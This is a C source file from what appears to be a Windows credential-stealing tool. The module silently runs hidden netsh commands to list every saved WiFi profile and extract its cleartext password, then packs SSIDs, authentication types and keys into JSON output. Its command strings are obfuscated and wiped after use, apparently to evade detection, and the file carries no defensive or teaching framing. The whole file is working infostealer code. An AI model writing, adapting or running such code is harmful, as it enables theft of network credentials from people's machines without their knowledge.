#include "zerin.h"
#include "commands/creds_json.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <io.h>
#include <fcntl.h>

/* ── WiFi password grabber ─────────────────────────────────────────────
   Runs `netsh wlan show profiles` to enumerate SSIDs, then for each
   runs `netsh wlan show profile name=X key=clear` to extract password.
   Uses CreateProcess + WaitForSingleObject for timeout protection. */

/* ── Run a command with timeout, capture stdout ────────────────────── */

static int run_cmd_capture(const char *cmd, char *output, size_t output_cap, DWORD timeout_ms) {
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE hReadPipe, hWritePipe;
    if (!CreatePipe(&hReadPipe, &hWritePipe, &sa, 0))
        return -1;
    SetHandleInformation(hReadPipe, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdOutput = hWritePipe;
    si.hStdError = hWritePipe;
    si.hStdInput = NULL;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = { 0 };

    /* Build command line: cmd.exe /c <command> */
    char cmd_line[1280];
    snprintf(cmd_line, sizeof(cmd_line), "cmd.exe /c %s", cmd);

    if (!CreateProcessA(NULL, cmd_line, NULL, NULL, TRUE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(hReadPipe);
        CloseHandle(hWritePipe);
        return -1;
    }
    CloseHandle(hWritePipe);  /* Close write end in parent so reads get EOF */
    CloseHandle(pi.hThread);

    /* Read from pipe with timeout using non-blocking PeekNamedPipe */
    size_t total = 0;
    DWORD start_tick = GetTickCount();

    while (total < output_cap - 1) {
        DWORD elapsed = GetTickCount() - start_tick;
        if (elapsed >= timeout_ms) {
            TerminateProcess(pi.hProcess, 1);
            break;
        }

        DWORD available = 0;
        if (!PeekNamedPipe(hReadPipe, NULL, 0, NULL, &available, NULL))
            break;

        if (available == 0) {
            /* Check if process exited */
            DWORD exitCode;
            if (GetExitCodeProcess(pi.hProcess, &exitCode) && exitCode != STILL_ACTIVE)
                break;
            Sleep(50);
            continue;
        }

        DWORD to_read = available;
        if (to_read > output_cap - 1 - total)
            to_read = (DWORD)(output_cap - 1 - total);

        DWORD bytes_read;
        if (!ReadFile(hReadPipe, output + total, to_read, &bytes_read, NULL))
            break;
        total += bytes_read;
    }

    /* Wait for process with remaining timeout */
    DWORD elapsed = GetTickCount() - start_tick;
    DWORD remaining = (elapsed < timeout_ms) ? (timeout_ms - elapsed) : 0;
    if (WaitForSingleObject(pi.hProcess, remaining) == WAIT_TIMEOUT)
        TerminateProcess(pi.hProcess, 1);

    CloseHandle(pi.hProcess);
    CloseHandle(hReadPipe);
    output[total] = '\0';
    return (int)total;
}

void creds_grab_wifi(json_buf_t *j, json_buf_t *errors) {
    jb_begin_arr(j, "wifi");

    /* Step 1: list profiles (10 second timeout) */
    char netsh_cmd[64];
    obf_decrypt_to(OBF_NETSH_PROFILES, netsh_cmd, sizeof(netsh_cmd));

    char *list_output = (char *)malloc(65536);
    if (!list_output) {
        obf_wipe(netsh_cmd, sizeof(netsh_cmd));
        jb_add_error(errors, "wifi", "memory allocation failed");
        jb_end_arr(j);
        return;
    }

    int list_len = run_cmd_capture(netsh_cmd, list_output, 65536, 10000);
    obf_wipe(netsh_cmd, sizeof(netsh_cmd));

    if (list_len <= 0) {
        free(list_output);
        jb_add_error(errors, "wifi", "netsh wlan show profiles failed or timed out");
        jb_end_arr(j);
        return;
    }

    /* Collect SSID names from output */
    char ssids[128][256];
    int count = 0;

    char *line = strtok(list_output, "\r\n");
    while (line && count < 128) {
        char *marker = strstr(line, ": ");
        if (!marker) { line = strtok(NULL, "\r\n"); continue; }
        if (!strstr(line, "Profile") && !strstr(line, "profile")) {
            line = strtok(NULL, "\r\n");
            continue;
        }
        marker += 2;
        size_t mlen = strlen(marker);
        while (mlen > 0 && (marker[mlen - 1] == '\n' || marker[mlen - 1] == '\r' || marker[mlen - 1] == ' '))
            marker[--mlen] = '\0';
        if (mlen == 0) { line = strtok(NULL, "\r\n"); continue; }
        strncpy(ssids[count], marker, 255);
        ssids[count][255] = '\0';
        count++;
        line = strtok(NULL, "\r\n");
    }
    free(list_output);

    /* Step 2: for each profile, get key (5 second timeout each) */
    char *profile_output = (char *)malloc(32768);
    if (!profile_output) {
        jb_end_arr(j);
        return;
    }

    for (int i = 0; i < count; i++) {
        char cmd[1024];
        char netsh_tmpl[128];
        obf_decrypt_to(OBF_NETSH_PROFILE_KEY, netsh_tmpl, sizeof(netsh_tmpl));
        snprintf(cmd, sizeof(cmd), netsh_tmpl, ssids[i]);
        obf_wipe(netsh_tmpl, sizeof(netsh_tmpl));

        int plen = run_cmd_capture(cmd, profile_output, 32768, 5000);
        if (plen <= 0) continue;

        char auth[128] = "";
        char key[256] = "";

        /* Parse output line by line */
        char *pline = strtok(profile_output, "\r\n");
        while (pline) {
            char *val;
            if ((val = strstr(pline, "Authentication")) != NULL ||
                (val = strstr(pline, "authentication")) != NULL) {
                char *colon = strstr(val, ": ");
                if (colon) {
                    colon += 2;
                    size_t vlen = strlen(colon);
                    while (vlen > 0 && (colon[vlen-1] == '\n' || colon[vlen-1] == '\r' || colon[vlen-1] == ' '))
                        colon[--vlen] = '\0';
                    strncpy(auth, colon, sizeof(auth) - 1);
                }
            }
            if ((val = strstr(pline, "Key Content")) != NULL ||
                (val = strstr(pline, "key content")) != NULL ||
                (val = strstr(pline, "Key content")) != NULL) {
                char *colon = strstr(val, ": ");
                if (colon) {
                    colon += 2;
                    size_t vlen = strlen(colon);
                    while (vlen > 0 && (colon[vlen-1] == '\n' || colon[vlen-1] == '\r' || colon[vlen-1] == ' '))
                        colon[--vlen] = '\0';
                    strncpy(key, colon, sizeof(key) - 1);
                }
            }
            pline = strtok(NULL, "\r\n");
        }

        jb_begin_obj(j);
        jb_kv(j, "ssid", ssids[i]);
        jb_kv(j, "auth", auth);
        jb_kv(j, "password", key);
        jb_end_obj(j);
    }

    free(profile_output);
    jb_end_arr(j);
}
